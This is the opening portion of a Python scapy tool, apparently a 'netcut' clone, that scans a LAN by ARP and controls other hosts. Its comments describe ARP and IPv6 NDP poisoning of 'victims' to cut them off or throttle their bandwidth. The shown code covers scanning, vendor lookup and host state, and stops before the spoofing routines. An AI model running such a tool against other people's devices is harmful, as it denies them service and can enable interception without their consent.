#!/usr/bin/env python3
"""
netcut.py - free LAN host control: ARP scan, per-host cut/resume, live
bandwidth, and anti-spoof protection.

Requires: scapy (pip install scapy) and Npcap (Windows) or libpcap (Linux/macOS).
Run with administrator / root privileges.

    python netcut.py                 # interactive shell
    python netcut.py scan            # one-shot scan
    python netcut.py cut 192.168.1.50
    python netcut.py resume all
    python netcut.py watch           # live bandwidth table
    python netcut.py protect
"""

from __future__ import annotations

import argparse
import atexit
import concurrent.futures
import ipaddress
import json
import os
import platform
import re
import shlex
import signal
import socket
import subprocess
import sys
import threading
import time
from dataclasses import dataclass, field

try:
    from scapy.all import (
        ARP,
        Ether,
        ICMPv6EchoRequest,
        ICMPv6ND_NA,
        ICMPv6ND_RS,
        ICMPv6NDOptDstLLAddr,
        ICMPv6NDOptSrcLLAddr,
        IP,
        IPv6,
        AsyncSniffer,
        Raw,
        conf,
        get_if_addr,
        get_if_hwaddr,
        sendp,
        srp,
    )
except ImportError:
    sys.stderr.write("scapy is required: pip install scapy\n")
    raise SystemExit(1)

from netcut_resolver import resolve_hosts

# ---------------------------------------------------------------------------
# ANSI
# ---------------------------------------------------------------------------
if platform.system() == "Windows":
    os.system("")

RESET = "\033[0m"
BOLD = "\033[1m"
DIM = "\033[2m"
RED = "\033[31m"
GRN = "\033[32m"
YEL = "\033[33m"
CYN = "\033[36m"

BCAST = "ff:ff:ff:ff:ff:ff"
ZERO = "00:00:00:00:00:00"

# When one or more devices are marked "priority", every other controllable
# device is throttled to this ceiling (kbps) so the priority devices keep the
# shared uplink. A router-free tool cannot grant priority directly; it makes
# room by capping the rest.
PRIORITY_OTHERS_KBPS = 1000.0

# ---------------------------------------------------------------------------
# OUI -> vendor (high-confidence subset). Load the full IEEE list with --oui.
# ---------------------------------------------------------------------------
OUI = {
    # Apple
    "00:03:93": "Apple", "00:0A:27": "Apple", "00:0A:95": "Apple",
    "00:1B:63": "Apple", "00:1E:C2": "Apple", "00:1F:F3": "Apple",
    "00:21:E9": "Apple", "00:23:12": "Apple", "00:25:00": "Apple",
    "00:26:08": "Apple", "00:26:B0": "Apple", "3C:07:54": "Apple",
    "40:6C:8F": "Apple", "68:AB:1E": "Apple", "F0:18:98": "Apple",
    "A4:83:E7": "Apple", "28:CF:E9": "Apple", "00:1C:B3": "Apple",
    # Intel
    "00:1B:21": "Intel", "00:1E:64": "Intel", "00:21:5C": "Intel",
    "00:24:D7": "Intel", "3C:97:0E": "Intel", "8C:16:45": "Intel",
    "A4:BB:6D": "Intel", "00:15:17": "Intel",
    # Cisco
    "00:00:0C": "Cisco", "00:1A:A1": "Cisco", "00:1B:0C": "Cisco",
    "00:1C:0E": "Cisco", "00:22:90": "Cisco", "00:25:45": "Cisco",
    # TP-Link
    "00:1D:0F": "TP-Link", "00:27:19": "TP-Link", "14:CC:20": "TP-Link",
    "50:C7:BF": "TP-Link", "A0:F3:C1": "TP-Link", "B0:BE:76": "TP-Link",
    "C4:6E:1F": "TP-Link", "F4:F2:6D": "TP-Link", "EC:08:6B": "TP-Link",
    # D-Link
    "00:1B:11": "D-Link", "00:22:B0": "D-Link", "1C:7E:E5": "D-Link",
    "28:10:7B": "D-Link", "78:54:2E": "D-Link", "B8:A3:86": "D-Link",
    "C8:BE:19": "D-Link", "F0:7D:68": "D-Link",
    # Netgear
    "00:09:5B": "Netgear", "00:14:6C": "Netgear", "00:1B:2F": "Netgear",
    "00:24:B2": "Netgear", "20:4E:7F": "Netgear", "28:C6:8E": "Netgear",
    "2C:B0:5D": "Netgear", "44:94:FC": "Netgear", "9C:3D:CF": "Netgear",
    "C0:3F:0E": "Netgear",
    # Asus
    "00:0C:6E": "Asus", "00:11:2F": "Asus", "00:1B:FC": "Asus",
    "00:1F:C6": "Asus", "08:60:6E": "Asus", "1C:87:2C": "Asus",
    "2C:56:DC": "Asus", "38:2C:4A": "Asus", "54:04:A6": "Asus",
    "AC:9E:17": "Asus",
    # Huawei
    "00:18:82": "Huawei", "00:1E:10": "Huawei", "00:25:68": "Huawei",
    "04:BD:70": "Huawei", "0C:96:BF": "Huawei", "20:F3:A3": "Huawei",
    "48:46:FB": "Huawei", "5C:4C:A9": "Huawei", "78:1D:BA": "Huawei",
    "AC:E2:15": "Huawei",
    # Xiaomi
    "00:9E:C8": "Xiaomi", "04:CF:8C": "Xiaomi", "0C:1D:AF": "Xiaomi",
    "14:F6:5A": "Xiaomi", "28:6C:07": "Xiaomi", "34:80:B3": "Xiaomi",
    "50:8F:4C": "Xiaomi", "64:B4:73": "Xiaomi", "78:11:DC": "Xiaomi",
    "8C:BE:BE": "Xiaomi",
    # Samsung
    "00:12:FB": "Samsung", "00:15:99": "Samsung", "00:1D:25": "Samsung",
    "00:21:19": "Samsung", "08:37:3D": "Samsung", "18:3A:2D": "Samsung",
    "28:39:5E": "Samsung", "34:23:BA": "Samsung", "5C:0A:5B": "Samsung",
    "78:1F:DB": "Samsung", "8C:77:12": "Samsung", "C0:BD:D1": "Samsung",
    "E8:50:8B": "Samsung",
    # Networking silicon
    "00:E0:4C": "Realtek", "00:10:18": "Broadcom", "00:03:7F": "Atheros",
    "00:13:74": "Atheros",
    # Google
    "3C:5A:B4": "Google", "54:60:09": "Google", "94:EB:2C": "Google",
    "F4:F5:D8": "Google", "A4:77:33": "Google", "6C:AD:F8": "Google",
    # Amazon
    "00:FC:8B": "Amazon", "0C:47:C9": "Amazon", "34:D2:70": "Amazon",
    "44:65:0D": "Amazon", "68:37:E9": "Amazon", "74:C2:46": "Amazon",
    "84:D6:D0": "Amazon", "A0:02:DC": "Amazon", "F0:27:2D": "Amazon",
    # Roku / Sonos
    "00:0D:4B": "Roku", "B0:A7:37": "Roku", "CC:6D:A0": "Roku",
    "D8:31:34": "Roku",
    "00:0E:58": "Sonos", "34:7E:5C": "Sonos", "48:A6:B8": "Sonos",
    "5C:AA:FD": "Sonos", "94:9F:3E": "Sonos", "B8:E9:37": "Sonos",
    # Ubiquiti / Aruba
    "00:15:6D": "Ubiquiti", "00:27:22": "Ubiquiti", "04:18:D6": "Ubiquiti",
    "24:A4:3C": "Ubiquiti", "44:D9:E7": "Ubiquiti", "68:D7:9A": "Ubiquiti",
    "78:8A:20": "Ubiquiti", "80:2A:A8": "Ubiquiti", "F0:9F:C2": "Ubiquiti",
    "00:0B:86": "Aruba", "00:1A:1E": "Aruba", "00:24:6C": "Aruba",
    "6C:F3:7F": "Aruba", "84:D4:7E": "Aruba", "94:B4:0F": "Aruba",
    "9C:1C:12": "Aruba", "D8:C7:C8": "Aruba",
    # Raspberry Pi / Espressif
    "B8:27:EB": "Raspberry Pi", "DC:A6:32": "Raspberry Pi",
    "E4:5F:01": "Raspberry Pi", "28:CD:C1": "Raspberry Pi",
    "24:0A:C4": "Espressif", "24:6F:28": "Espressif", "2C:3A:E8": "Espressif",
    "30:AE:A4": "Espressif", "3C:71:BF": "Espressif", "5C:CF:7F": "Espressif",
    "84:0D:8E": "Espressif", "A4:CF:12": "Espressif", "B4:E6:2D": "Espressif",
    "C4:4F:33": "Espressif", "DC:4F:22": "Espressif", "EC:FA:BC": "Espressif",
    "F4:CF:A2": "Espressif",
    # Consumer electronics
    "00:1C:62": "LG", "00:1E:75": "LG", "2C:54:CF": "LG", "40:B0:34": "LG",
    "58:A2:B5": "LG", "6C:40:08": "LG", "A8:16:B2": "LG", "C4:36:6C": "LG",
    "00:13:A9": "Sony", "00:1A:80": "Sony", "00:24:8C": "Sony",
    "30:F9:ED": "Sony", "54:42:49": "Sony", "78:84:3C": "Sony", "FC:0F:E6": "Sony",
    "00:12:5A": "Microsoft", "00:15:5D": "Microsoft", "00:17:FA": "Microsoft",
    "00:1D:D8": "Microsoft", "28:18:78": "Microsoft", "48:50:73": "Microsoft",
    "7C:1E:52": "Microsoft", "C8:3F:26": "Microsoft",
    # PC OEMs
    "00:06:5B": "Dell", "00:0B:DB": "Dell", "00:0F:1F": "Dell",
    "00:11:43": "Dell", "00:14:22": "Dell", "00:1A:A0": "Dell",
    "00:1C:23": "Dell", "00:21:9B": "Dell", "00:24:E8": "Dell",
    "18:03:73": "Dell", "24:B6:FD": "Dell", "B8:2A:72": "Dell",
    "00:01:E6": "HP", "00:02:A5": "HP", "00:0D:9D": "HP", "00:0E:7F": "HP",
    "00:0F:20": "HP", "00:10:83": "HP", "00:11:0A": "HP", "00:12:79": "HP",
    "00:13:21": "HP", "3C:4A:92": "HP", "6C:3B:E5": "HP", "94:57:A5": "HP",
    "00:12:FE": "Lenovo", "00:1E:37": "Lenovo", "00:22:64": "Lenovo",
    "28:D2:44": "Lenovo", "60:02:92": "Lenovo", "68:F7:28": "Lenovo",
    "C8:5B:76": "Lenovo",
    "00:01:24": "Acer", "00:0A:E4": "Acer", "00:16:D3": "Acer",
    "20:6A:8A": "Acer", "C0:7C:D1": "Acer",
    "00:00:39": "Toshiba", "00:0E:7B": "Toshiba", "00:1E:4C": "Toshiba",
    "00:22:43": "Toshiba",
    # Mobile / telecom
    "00:0A:28": "Motorola", "00:1A:1B": "Motorola", "00:1E:46": "Motorola",
    "00:23:24": "Motorola", "40:78:6A": "Motorola", "5C:51:88": "Motorola",
    "78:9E:D8": "Motorola", "A4:70:D6": "Motorola",
    "00:02:EE": "Nokia", "00:0B:E1": "Nokia", "00:0F:BB": "Nokia",
    "00:12:62": "Nokia", "00:15:A0": "Nokia", "00:18:42": "Nokia",
    "00:1A:DC": "Nokia", "00:1D:FD": "Nokia", "00:21:08": "Nokia",
    "00:23:B4": "Nokia",
    "00:15:EB": "ZTE", "00:19:C6": "ZTE", "00:1E:73": "ZTE",
    "00:22:93": "ZTE", "00:25:12": "ZTE", "00:26:ED": "ZTE",
    "04:C0:6F": "ZTE", "08:18:1A": "ZTE", "2C:26:C5": "ZTE",
    "34:4B:50": "ZTE", "5C:E0:C5": "ZTE", "9C:A9:E4": "ZTE",
    # Enterprise / ISP
    "00:0C:42": "MikroTik", "08:55:31": "MikroTik", "18:FD:74": "MikroTik",
    "2C:C8:1B": "MikroTik", "48:8F:5A": "MikroTik", "6C:3B:6B": "MikroTik",
    "74:4D:28": "MikroTik", "CC:2D:E0": "MikroTik", "DC:2C:6E": "MikroTik",
    "E4:8D:8C": "MikroTik",
    "00:05:85": "Juniper", "00:12:1E": "Juniper", "00:19:E2": "Juniper",
    "00:1B:C0": "Juniper", "00:1F:12": "Juniper", "00:21:59": "Juniper",
    "00:22:83": "Juniper", "00:23:9C": "Juniper", "00:24:DC": "Juniper",
    "2C:6B:F5": "Juniper",
    "00:1D:68": "Technicolor", "00:1E:E5": "Technicolor", "00:22:07": "Technicolor",
    "00:24:37": "Technicolor", "00:26:36": "Technicolor", "1C:1B:68": "Technicolor",
    "38:43:7D": "Technicolor", "5C:35:3B": "Technicolor", "7C:03:4C": "Technicolor",
    "00:1F:9F": "Sagemcom", "00:24:5F": "Sagemcom", "34:6B:D3": "Sagemcom",
    "5C:DC:96": "Sagemcom", "68:8F:84": "Sagemcom", "A0:2B:B8": "Sagemcom",
    "C0:D9:62": "Sagemcom",
    "00:1C:4A": "AVM", "00:1F:3F": "AVM", "5C:49:7D": "AVM",
    "9C:C7:A6": "AVM", "C8:0E:14": "AVM",
    "00:1F:A4": "Fiberhome", "04:5A:95": "Fiberhome", "10:5F:49": "Fiberhome",
    "30:F3:35": "Fiberhome", "48:57:02": "Fiberhome", "58:41:20": "Fiberhome",
    "7C:39:85": "Fiberhome", "9C:28:EF": "Fiberhome", "BC:30:7D": "Fiberhome",
    "00:0F:E2": "H3C", "00:23:89": "H3C", "0C:DA:41": "H3C",
    "3C:8C:40": "H3C", "58:60:5F": "H3C", "70:F9:6D": "H3C",
    "94:0B:19": "H3C", "B0:5A:DA": "H3C",
    # Gaming / printers / smart home
    "00:09:BF": "Nintendo", "00:17:AB": "Nintendo", "00:1B:EA": "Nintendo",
    "00:1E:35": "Nintendo", "00:21:BD": "Nintendo", "00:23:CC": "Nintendo",
    "00:24:F3": "Nintendo", "00:26:59": "Nintendo", "34:AF:2C": "Nintendo",
    "40:F4:07": "Nintendo", "58:BD:A3": "Nintendo", "78:A2:A0": "Nintendo",
    "98:B6:E9": "Nintendo", "E8:4E:CE": "Nintendo",
    "00:00:85": "Canon", "00:1E:8F": "Canon", "00:23:8E": "Canon",
    "2C:9E:FC": "Canon", "88:87:17": "Canon", "F4:81:39": "Canon",
    "00:00:48": "Epson", "00:26:AB": "Epson", "08:00:37": "Epson",
    "44:D2:44": "Epson", "A4:EE:57": "Epson",
    "00:1B:A9": "Brother", "00:80:77": "Brother", "30:05:5C": "Brother",
    "3C:2A:F4": "Brother", "80:02:DF": "Brother",
    "00:1F:E1": "Philips", "00:22:6B": "Philips", "00:26:8A": "Philips",
    "08:00:1F": "Philips", "A0:E4:53": "Philips",
    "00:11:50": "Belkin", "08:86:3B": "Belkin", "94:10:3E": "Belkin",
    "B4:75:0E": "Belkin", "EC:1A:59": "Belkin",
    "00:12:17": "Linksys", "00:14:BF": "Linksys", "00:18:39": "Linksys",
    "00:1A:70": "Linksys", "00:1D:7E": "Linksys", "00:23:69": "Linksys",
    "00:25:9C": "Linksys", "48:F8:B3": "Linksys", "C0:56:27": "Linksys",
    "00:B0:0C": "Tenda", "04:95:73": "Tenda", "08:10:78": "Tenda",
    "C8:3A:35": "Tenda", "D8:32:14": "Tenda",
    # Virtualization
    "52:54:00": "QEMU", "08:00:27": "VirtualBox", "00:0C:29": "VMware",
    "00:50:56": "VMware", "00:16:3E": "Xen", "02:42": "Docker",
    "00:1C:42": "Parallels", "00:15:5D": "Hyper-V",
}


def _resource_dir() -> str:
    """Directory holding bundled data files (works in source and frozen exe)."""
    base = getattr(sys, "_MEIPASS", None)
    if base:
        return base
    return os.path.dirname(os.path.abspath(__file__))


def _writable_state_path() -> str:
    """Persistent per-user state path. Never write inside the install dir."""
    if platform.system() == "Windows":
        base = os.environ.get("APPDATA") or os.path.expanduser("~")
    else:
        base = os.environ.get("XDG_CONFIG_HOME") or os.path.expanduser("~/.config")
    folder = os.path.join(base, "netcut")
    try:
        os.makedirs(folder, exist_ok=True)
    except OSError:
        folder = _resource_dir()
    return os.path.join(folder, "netcut_state.json")


_DATA_DIR = os.path.join(_resource_dir(), "data")


def _load_local_oui() -> dict[str, str]:
    """Load a bundled full OUI table (nmap-mac-prefixes, oui.csv, or manuf)."""
    table: dict[str, str] = {}
    for name in ("nmap-mac-prefixes", "oui.csv", "manuf"):
        path = os.path.join(_DATA_DIR, name)
        if not os.path.exists(path):
            continue
        try:
            with open(path, "r", encoding="utf-8", errors="ignore") as fh:
                if name.endswith(".csv"):
                    for line in fh:
                        parts = line.strip().split(",")
                        if len(parts) >= 3 and len(parts[1]) == 6:
                            hexed = parts[1].upper()
                            key = f"{hexed[0:2]}:{hexed[2:4]}:{hexed[4:6]}"
                            table.setdefault(key, parts[2].strip())
                else:
                    for line in fh:
                        line = line.strip()
                        if not line or line.startswith("#"):
                            continue
                        parts = line.split(None, 1)
                        if len(parts) < 2:
                            continue
                        hexed = parts[0].replace(":", "").replace("-", "")
                        if len(hexed) < 6:
                            continue
                        key = f"{hexed[0:2]}:{hexed[2:4]}:{hexed[4:6]}".upper()
                        table.setdefault(key, parts[1].split("\t")[0].strip())
        except OSError:
            continue
        if table:
            break
    return table


OUI_EXTRA: dict[str, str] = _load_local_oui()


def oui_lookup(mac: str, extra: dict[str, str] | None = None) -> str:
    key = mac[:8].upper()
    if extra and key in extra:
        return extra[key]
    if key in OUI_EXTRA:
        return OUI_EXTRA[key]
    return OUI.get(key, "")


def load_oui_csv(path: str) -> dict[str, str]:
    table: dict[str, str] = {}
    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as fh:
            for line in fh:
                parts = line.strip().split(",")
                if len(parts) < 2:
                    continue
                prefix = parts[0].replace("-", ":").upper()
                if len(prefix) == 8 and prefix.count(":") == 2:
                    table[prefix] = parts[1].strip()
    except OSError as exc:
        sys.stderr.write(f"could not read OUI file: {exc}\n")
    return table


# ---------------------------------------------------------------------------
# Network detection
# ---------------------------------------------------------------------------
def _mask_from_int(value: int) -> str | None:
    try:
        raw = int(value).to_bytes(4, "big", signed=False)
    except (OverflowError, ValueError):
        return None
    for candidate in {int(value), int.from_bytes(raw, "little")}:
        if 0 <= candidate <= 0xFFFFFFFF:
            addr = ipaddress.IPv4Address(candidate)
            bits = f"{int(addr):032b}"
            if "01" not in bits and "1" in bits:
                return str(addr)
    return None


def _netmask_for(iface: str, ip: str) -> str:
    try:
        from scapy.arch import get_if_netmask

        mask = get_if_netmask(iface)
        if mask and mask != "0.0.0.0":
            return mask
    except Exception:
        pass
    try:
        for route in conf.route.routes:
            if len(route) >= 5 and route[3] == iface and route[4] == ip:
                mask = route[1]
                if isinstance(mask, str) and mask.count(".") == 3:
                    return mask
                if isinstance(mask, int):
                    converted = _mask_from_int(mask)
                    if converted:
                        return converted
    except Exception:
        pass
    return "255.255.255.0"


@dataclass
class Config:
    iface: str
    ip: str
    mac: str
    gateway_ip: str
    gateway_mac: str = ""
    netmask: str = "255.255.255.0"
    cidr: str = ""


def detect_network(cidr: str | None = None, iface_name: str | None = None) -> Config:
    default_iface, _addr, gateway = conf.route.route("0.0.0.0")
    iface = iface_name or default_iface
    ip = get_if_addr(iface)
    mac = get_if_hwaddr(iface)
    if not mac or mac == ZERO:
        raise SystemExit(f"could not determine MAC for interface {iface}")
    netmask = _netmask_for(iface, ip)
    network = ipaddress.ip_network(f"{ip}/{netmask}", strict=False)
    if cidr:
        network = ipaddress.ip_network(cidr, strict=False)
    if not gateway or gateway == "0.0.0.0":
        raise SystemExit("no default gateway found; pass --cidr or check the interface")
    return Config(
        iface=iface,
        ip=ip,
        mac=mac,
        gateway_ip=gateway,
        netmask=str(network.netmask),
        cidr=str(network),
    )


def arp_probe(
    iface: str,
    targets: list[str],
    timeout: float = 3.0,
    chunk: int = 64,
    retries: int = 1,
    own_mac: str = "",
    own_ip: str = "",
) -> dict[str, str]:
    """Send ARP who-has for every target and collect replies.

    Parses the ARP layer directly instead of matching Ether/ARP pairs, because
    some Windows Wi-Fi captures deliver replies wrapped in a synthetic 802.1Q
    header that srp() fails to pair with the request.

    Only replies addressed to us are accepted. Without that check the sniffer
    also sees our own poison frames (which claim a victim's IP lives at our
    MAC) and rewrites the victim's MAC to ours on every rescan, which silently
    breaks an active cut.
    """
    replies: dict[str, str] = {}
    lock = threading.Lock()
    own_mac = own_mac.lower()
    target_set = set(targets)

    def collect(packet) -> None:
        if not packet.haslayer(ARP) or packet[ARP].op != 2:
            return
        arp = packet[ARP]
        psrc = arp.psrc
        hwsrc = arp.hwsrc.lower()
        hwdst = arp.hwdst.lower()
        eth_dst = packet[Ether].dst.lower() if Ether in packet else ""
        if psrc not in target_set:
            return
        if own_mac and hwsrc == own_mac and psrc != own_ip:
            return  # our own poison/restore frame, not a real reply
        if own_mac and hwdst != own_mac and eth_dst not in (own_mac, BCAST):
            return  # not addressed to this machine
        with lock:
            replies[psrc] = hwsrc

    sniffer = AsyncSniffer(iface=iface, filter="arp", store=False, prn=collect)
    sniffer.start()
    try:
        time.sleep(0.4)
        for _ in range(max(1, retries)):
            for start in range(0, len(targets), chunk):
                batch = targets[start : start + chunk]
                frames = [Ether(dst=BCAST) / ARP(pdst=ip) for ip in batch]
                sendp(frames, iface=iface, verbose=0)
                time.sleep(0.02)
            time.sleep(timeout)
    finally:
        sniffer.stop()
    return replies


def resolve_mac(
    ip: str, iface: str, timeout: float = 3.0, own_mac: str = "", own_ip: str = ""
) -> str:
    return arp_probe(
        iface, [ip], timeout=timeout, retries=1, own_mac=own_mac, own_ip=own_ip
    ).get(ip, "")


def _eui64_link_local(mac: str) -> str:
    """IPv6 link-local address a device derives from its own MAC (SLAAC)."""
    try:
        b = bytes.fromhex(mac.replace(":", "").replace("-", ""))
    except ValueError:
        return ""
    if len(b) != 6:
        return ""
    eui = bytes([b[0] ^ 0x02]) + b[1:3] + b"\xff\xfe" + b[3:]
    groups = [f"{eui[i] << 8 | eui[i + 1]:x}" for i in range(0, 8, 2)]
    return "fe80::" + ":".join(groups)


# ---------------------------------------------------------------------------
# Host model
# ---------------------------------------------------------------------------
@dataclass
class Host:
    ip: str
    mac: str
    hostname: str = ""
    vendor: str = ""
    protected: bool = False
    poisoned: bool = False
    whitelisted: bool = False
    priority: bool = False
    limit_kbps: float = 0.0
    alias: str = ""
    device_type: str = ""
    latency_ms: float = 0.0
    last_seen: float = 0.0
    rx: int = 0
    tx: int = 0
    rate_in: float = 0.0
    rate_out: float = 0.0
    ipv6: set[str] = field(default_factory=set)


def classify_device(vendor: str, hostname: str, is_gateway: bool = False) -> str:
    if is_gateway:
        return "Router"
    v = (vendor or "").lower()
    h = (hostname or "").lower()
    if any(k in v for k in ("wyze", "ring", "nest", "arlo", "blink", "reolink", "hikvision", "dahua")):
        return "Camera"
    if any(k in v for k in ("espressif", "raspberry", "tuya", "shelly", "sonoff", "itead")):
        return "IoT"
    if any(k in v for k in ("canon", "epson", "brother", "xerox")) or "printer" in h:
        return "Printer"
    if any(k in v for k in ("nintendo", "sony interactive")) or "xbox" in h or "playstation" in h:
        return "Console"
    if any(k in v for k in ("roku", "vizio", "tcl", "hisense", "lg electronics", "sonos", "google", "amazon")):
        return "TV / media"
    if any(k in v for k in ("ubiquiti", "aruba", "cisco", "netgear", "tp-link", "d-link", "mikrotik",
                            "juniper", "commscope", "technicolor", "sagemcom", "fiberhome", "h3c", "avm")):
        return "Network"
    if any(k in v for k in ("apple", "samsung", "xiaomi", "huawei", "oneplus", "oppo", "vivo",
                            "motorola", "nokia", "realme")):
        return "Phone / tablet"
    if any(k in v for k in ("intel", "dell", "lenovo", "acer", "asus", "toshiba", "micro-star",
                            "gigabyte", "microsoft", "hewlett")):
        return "Computer"
    if "iphone" in h or "ipad" in h or "android" in h:
        return "Phone / tablet"
    if "tv" in h:
        return "TV / media"
    if any(k in h for k in ("desktop", "laptop", "-pc", "pc-")):
        return "Computer"
    return "Device"


_STATE_PATH = _writable_state_path()


# ---------------------------------------------------------------------------
# Engine
# ---------------------------------------------------------------------------
class Engine:
    def __init__(self, cfg: Config, interval: float = 1.5, oui: dict | None = None):
        self.cfg = cfg
        self.interval = interval
        self.oui = oui or {}
        self.state = self._load_state()
        self.hosts: dict[str, Host] = {}
        self.active: set[str] = set()
        # Devices we throttled on behalf of priority mode, so we can lift
        # exactly those again (never a limit the user set by hand).
        self._priority_limited: set[str] = set()
        self.protect_on = False
        self.paused = False
        self._stop = threading.Event()
        self._lock = threading.Lock()
        self._shutdown_done = False
        self._stats_sniffer: AsyncSniffer | None = None
        self._protect_sniffer: AsyncSniffer | None = None
        self._relay_sniffer: AsyncSniffer | None = None
        self._v6_sniffer: AsyncSniffer | None = None
        # IPv6 addresses seen for each MAC. Needed because NDP has to be
        # poisoned per address, unlike ARP where the IPv4 address is known.
        self._v6_by_mac: dict[str, set[str]] = {}
        self._mac_by_v6: dict[str, str] = {}
        # Real link-local per MAC. Devices increasingly randomize their
        # interface identifier (RFC 7217 / privacy), so the EUI-64 guess is
        # wrong for them; the actual link-local is learned from the wire.
        self._ll_by_mac: dict[str, str] = {}
        self._gateway_ll = ""
        self._v6_probing = False
        self._v6_lock = threading.Lock()
        self._buckets: dict[tuple[str, str], list[float]] = {}
        self._rate_lock = threading.Lock()
        # Hosts recently released from control stay on the relay until their
        # own ARP cache notices the change. Many Wi-Fi access points drop
        # frames whose Ethernet source is spoofed, so the classic "restore
        # ARP" burst cannot always reach the victim. Relaying at full speed
        # for a short grace window makes pause/resume instant and safe.
        self._grace: dict[str, float] = {}
        self._grace_seconds = 150.0
        self._timers: list[threading.Thread] = []
        self._worker = threading.Thread(target=self._run, daemon=True)
        self._worker.start()
        atexit.register(self.shutdown)

    # -- persistent state ----------------------------------------------------
    @staticmethod
    def _load_state() -> dict:
        candidates = [_STATE_PATH]
        legacy = os.path.join(os.path.dirname(os.path.abspath(__file__)), "netcut_state.json")
        if legacy not in candidates:
            candidates.append(legacy)
        for path in candidates:
            try:
                with open(path, "r", encoding="utf-8") as fh:
                    data = json.load(fh)
                    if isinstance(data, dict):
                        data.setdefault("aliases", {})
                        data.setdefault("whitelist", [])
                        data.setdefault("priority", [])
                        data.setdefault("names", {})
                        return data
            except Exception:
                continue
        return {"aliases": {}, "whitelist": [], "priority": [], "names": {}}

    def _save_state(self) -> None:
        try:
            with open(_STATE_PATH, "w", encoding="utf-8") as fh:
                json.dump(self.state, fh, indent=2)
        except Exception:
            pass

    def set_alias(self, ip: str, alias: str) -> str:
        host = self.hosts.get(ip)
        if not host:
            return f"unknown host {ip}"
        alias = alias.strip()
        host.alias = alias
        if alias:
            self.state["aliases"][host.mac.lower()] = alias
        else:
            self.state["aliases"].pop(host.mac.lower(), None)
        self._save_state()
        return f"renamed {ip} to {alias}" if alias else f"cleared alias for {ip}"

    def set_whitelist(self, ip: str, value: bool) -> str:
        host = self.hosts.get(ip)
        if not host:
            return f"unknown host {ip}"
        host.whitelisted = bool(value)
        mac = host.mac.lower()
        whitelist = set(self.state.get("whitelist", []))
        if value:
            whitelist.add(mac)
        else:
            whitelist.discard(mac)
        self.state["whitelist"] = sorted(whitelist)
        self._save_state()
        if value and host.poisoned:
            self.release(ip)
        if value and host.priority:
            # whitelisting a device also drops it from priority targeting
            self.set_priority(ip, False)
        else:
            self._apply_priority()
        return f"{ip} {'whitelisted' if value else 'un-whitelisted'}"

    # -- priority (favour a device by throttling everyone else) ---------------
    def set_priority(self, ip: str, value: bool) -> str:
        host = self.hosts.get(ip)
        if not host:
            return f"unknown host {ip}"
        if host.protected:
            return f"refusing to prioritize protected host {ip} (self/gateway)"
        host.priority = bool(value)
        mac = host.mac.lower()
        chosen = set(self.state.get("priority", []))
        if value:
            chosen.add(mac)
            # a favoured device must not itself be cut or throttled
            if host.poisoned:
                self.release(ip)
            host.limit_kbps = 0.0
            self._priority_limited.discard(ip)
        else:
            chosen.discard(mac)
        self.state["priority"] = sorted(chosen)
        self._save_state()
        self._apply_priority()
        if value:
            return f"{ip} prioritized (others capped at {PRIORITY_OTHERS_KBPS:g} kbps)"
        return f"{ip} no longer prioritized"

    def _eligible_for_priority_throttle(self, host: Host) -> bool:
        """A device we may freely cap to make room for the priority ones:
        not self/gateway, not trusted, not itself a priority device, and not
        already under a cut or limit the user set by hand."""
        if host.protected or host.whitelisted or host.priority:
            return False
        if host.poisoned and host.ip not in self._priority_limited:
            return False  # user is already controlling it; leave it alone
        return True

    def _apply_priority(self) -> None:
        """Reconcile priority mode: if any device is favoured, cap every other
        eligible device; otherwise lift exactly the caps we added."""
        with self._lock:
            hosts = list(self.hosts.values())
        if any(h.priority for h in hosts):
            for host in hosts:
                if self._eligible_for_priority_throttle(host):
                    self._priority_limited.add(host.ip)
                    self.set_limit(host.ip, PRIORITY_OTHERS_KBPS)
        else:
            for ip in list(self._priority_limited):
                self._priority_limited.discard(ip)
                host = self.hosts.get(ip)
                if host is None:
                    continue
                host.limit_kbps = 0.0
                if host.poisoned:
                    self.release(ip)

    # -- discovery -----------------------------------------------------------
    def resolve_gateway(self) -> None:
        if not self.cfg.gateway_mac:
            self.cfg.gateway_mac = resolve_mac(
                self.cfg.gateway_ip,
                self.cfg.iface,
                own_mac=self.cfg.mac,
                own_ip=self.cfg.ip,
            )
        if not self.cfg.gateway_mac:
            raise SystemExit(f"gateway {self.cfg.gateway_ip} did not answer ARP")

    def scan(self, resolve_names: bool = True, deep: bool = False) -> None:
        self.resolve_gateway()
        network = ipaddress.ip_network(self.cfg.cidr, strict=False)
        targets = [str(host) for host in network.hosts()]
        found: dict[str, str] = arp_probe(
            self.cfg.iface,
            targets,
            timeout=3.0,
            retries=1,
            own_mac=self.cfg.mac,
            own_ip=self.cfg.ip,
        )
        found = {
            ip: mac
            for ip, mac in found.items()
            if ipaddress.ip_address(ip) in network
            # never let one of our own poison frames redefine a device
            and not (mac.lower() == self.cfg.mac.lower() and ip != self.cfg.ip)
        }
        found[self.cfg.gateway_ip] = self.cfg.gateway_mac.lower()
        found[self.cfg.ip] = self.cfg.mac.lower()

        names: dict[str, str] = {}
        if resolve_names:
            try:
                names = resolve_hosts(self.cfg.iface, list(found), deep=deep)
            except Exception:
                names = {}

        whitelist = set(self.state.get("whitelist", []))
        prioritized = set(self.state.get("priority", []))
        with self._lock:
            for ip, mac in found.items():
                existing = self.hosts.get(ip)
                if existing is None:
                    existing = Host(ip=ip, mac=mac)
                    self.hosts[ip] = existing
                existing.mac = mac
                existing.vendor = oui_lookup(mac, self.oui)
                existing.protected = ip in (self.cfg.ip, self.cfg.gateway_ip)
                existing.last_seen = time.time()
                mac_key = mac.lower()
                existing.alias = self.state.get("aliases", {}).get(mac_key, "")
                existing.whitelisted = mac_key in whitelist
                existing.priority = mac_key in prioritized
                resolved = names.get(ip, "")
                if resolved:
                    existing.hostname = resolved
                elif not existing.hostname:
                    existing.hostname = self.state.get("names", {}).get(mac_key, "")
                if existing.hostname:
                    self.state["names"][mac_key] = existing.hostname
                existing.device_type = classify_device(
                    existing.vendor,
                    existing.hostname,
                    ip == self.cfg.gateway_ip,
                )
            for ip in list(self.hosts):
                # keep hosts we are actively cutting so shutdown can still
                # restore their ARP entries if they stop answering probes
                if ip not in found and not self.hosts[ip].poisoned:
                    del self.hosts[ip]
                    self.active.discard(ip)
        self._save_state()
        # Fold any newly-seen devices into priority mode so a favoured host
        # keeps its edge as the network changes under it.
        self._apply_priority()
        # Map IPv6 neighbours in the background so a cut can sever v6 the
        # instant it is requested, without waiting to observe live traffic.
        self._probe_v6_async()

    def deep_scan(self) -> None:
        self.scan(resolve_names=True, deep=True)

    def _resolve_hostnames(self, ips: list[str]) -> None:
